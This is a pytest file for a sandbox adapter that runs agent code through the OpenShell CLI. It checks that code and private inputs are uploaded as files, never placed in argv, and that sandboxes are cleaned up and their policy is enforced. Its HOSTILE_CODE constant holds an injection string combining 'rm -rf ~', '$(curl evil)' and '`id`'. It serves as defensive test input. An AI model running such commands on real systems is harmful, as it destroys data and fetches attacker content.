"""P7 OpenShell sandbox adapter with a fake CLI: what reaches the command line, and cleanup.

The device checks (network refused, no credentials, Landlock, process and memory caps) are in
tests/spark/test_p7_openshell_device.py.
"""

from __future__ import annotations

import subprocess
from pathlib import Path
from typing import Any

import pytest

from pel_core.agents.openshell import (
    BOOTSTRAP,
    MAX_CODE_BYTES,
    MAX_OUTPUT_BYTES,
    OpenShellConfig,
    OpenShellSandbox,
    SandboxCanceled,
    SandboxError,
    policy_digest,
)

ROOT = Path(__file__).resolve().parents[2]
POLICY = ROOT / "deploy/openshell/agent-compute-policy.yaml"
HOSTILE_CODE = "result = 6 * 7  # '; rm -rf ~ ; $(curl evil) `id`"
PRIVATE_INPUT = {"excerpt": "private text that must stay out of argv"}


class FakeCli:
    def __init__(self, exec_result: tuple[int, str] = (0, '{"result": 42}\n'),
                 fail: str | None = None) -> None:  # fmt: skip
        self.calls: list[list[str]] = []
        self.kwargs: list[dict[str, Any]] = []
        self.uploaded: dict[str, bytes] = {}
        self.exec_result, self.fail = exec_result, fail

    def __call__(self, argv: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        self.calls.append(argv)
        self.kwargs.append(kwargs)
        verb = argv[1:3]
        if verb == ["sandbox", "upload"]:
            self.uploaded[argv[5]] = Path(argv[4]).read_bytes()
        if verb == ["sandbox", "exec"]:
            if self.fail == "exec_timeout":
                raise subprocess.TimeoutExpired(argv, 1)
            code, out = self.exec_result
            return subprocess.CompletedProcess(argv, code, out, "")
        if verb == ["sandbox", "create"] and self.fail == "create":
            return subprocess.CompletedProcess(argv, 1, "", "error")
        if verb == ["sandbox", "list"]:
            listing = "NAME CREATED PHASE\npel-agent-0011aabb x Ready\nsomeone-else x Ready\n"
            return subprocess.CompletedProcess(argv, 0, listing, "")
        return subprocess.CompletedProcess(argv, 0, "", "")


def sandbox(cli: FakeCli, policy: Path = POLICY) -> OpenShellSandbox:
    config = OpenShellConfig(
        binary=Path("/opt/openshell"), cli_config_home=Path("/cfg"), policy=policy,
        policy_sha256=policy_digest(POLICY),
    )  # fmt: skip
    return OpenShellSandbox(config, runner=cli)


def test_code_and_inputs_travel_as_files_never_on_a_command_line() -> None:
    cli = FakeCli()
    result = sandbox(cli).run(HOSTILE_CODE, PRIVATE_INPUT, timeout_seconds=20)
    assert result.ok
    assert result.value == 42
    flat = " ".join(" ".join(argv) for argv in cli.calls)
    assert "rm -rf" not in flat
    assert "private text" not in flat
    assert cli.uploaded["/sandbox/in/code.py"] == HOSTILE_CODE.encode()
    assert b"private text" in cli.uploaded["/sandbox/in/input.json"]
    assert cli.uploaded["/sandbox/in/main.py"] == BOOTSTRAP.encode()
    for kwargs in cli.kwargs:
        assert kwargs["stdin"] is subprocess.DEVNULL
        assert "shell" not in kwargs
        assert set(kwargs["env"]) == {"PATH", "HOME", "XDG_CONFIG_HOME",
                                      "OPENSHELL_GATEWAY_ENDPOINT", "NO_COLOR"}  # fmt: skip
        assert kwargs["env"]["OPENSHELL_GATEWAY_ENDPOINT"] == "https://127.0.0.1:17670"
    create = next(a for a in cli.calls if a[1:3] == ["sandbox", "create"])
    assert create[create.index("--policy") + 1] == str(POLICY)
    assert "--no-auto-providers" in create
    assert create[create.index("--memory") + 1] == "256Mi"
    run = next(a for a in cli.calls if a[1:3] == ["sandbox", "exec"])
    assert run[-3:] == ["python3", "-I", "/sandbox/in/main.py"]


@pytest.mark.parametrize("fail", ["create", "exec_timeout"])
def test_the_sandbox_is_always_deleted(fail: str) -> None:
    cli = FakeCli(fail=fail)
    box = sandbox(cli)
    if fail == "create":
        with pytest.raises(SandboxError):
            box.run("result = 1", {}, timeout_seconds=5)
    else:
        assert box.run("result = 1", {}, timeout_seconds=5).error == "timeout"
    created = next(a for a in cli.calls if a[1:3] == ["sandbox", "create"])
    name = created[created.index("--name") + 1]
    assert cli.calls[-1] == ["/opt/openshell", "sandbox", "delete", name]
    assert len(name) <= 19


def test_a_changed_policy_file_is_refused(tmp_path: Path) -> None:
    edited = tmp_path / "policy.yaml"
    edited.write_text(POLICY.read_text() + "network_policies: {}\n")
    cli = FakeCli()
    with pytest.raises(SandboxError, match="policy_changed"):
        sandbox(cli, edited).run("result = 1", {}, timeout_seconds=5)
    assert cli.calls == []


def test_the_reviewed_policy_has_no_network_rules_and_requires_landlock() -> None:
    text = POLICY.read_text()
    assert "network_policies" not in text
    assert "compatibility: hard_requirement" in text
    assert 'run_as_user: "1500"' in text


def test_oversized_code_or_inputs_are_refused_before_anything_starts() -> None:
    cli = FakeCli()
    with pytest.raises(SandboxError, match="too_large"):
        sandbox(cli).run("x" * (MAX_CODE_BYTES + 1), {}, timeout_seconds=5)
    with pytest.raises(SandboxError, match="too_large"):
        sandbox(cli).run("result = 1", {"v": "x" * 70_000}, timeout_seconds=5)
    assert cli.calls == []


def test_cancellation_before_start_runs_nothing() -> None:
    cli = FakeCli()
    with pytest.raises(SandboxCanceled):
        sandbox(cli).run("result = 1", {}, timeout_seconds=5, should_cancel=lambda: True)
    assert cli.calls == []


@pytest.mark.parametrize(
    ("returned", "error"),
    [
        ((124, ""), "timeout"),
        ((137, ""), "exit_137"),
        ((4, '{"error": "no_result"}\n'), "no_result"),
        ((0, "not json\n"), "bad_output"),
        ((0, '{"result": 1, "extra": 2}\n'), "bad_output"),
        ((0, '{"result": "' + "x" * MAX_OUTPUT_BYTES + '"}\n'), "too_large"),
    ],
)
def test_outputs_other_than_one_result_are_failures(returned: tuple[int, str], error: str) -> None:
    result = sandbox(FakeCli(exec_result=returned)).run("result = 1", {}, timeout_seconds=5)
    assert not result.ok
    assert result.error == error


def test_reap_deletes_only_mcp_pel_sandboxes() -> None:
    cli = FakeCli()
    assert sandbox(cli).reap() == 1
    deletes = [a for a in cli.calls if a[1:3] == ["sandbox", "delete"]]
    assert deletes == [["/opt/openshell", "sandbox", "delete", "pel-agent-0011aabb"]]
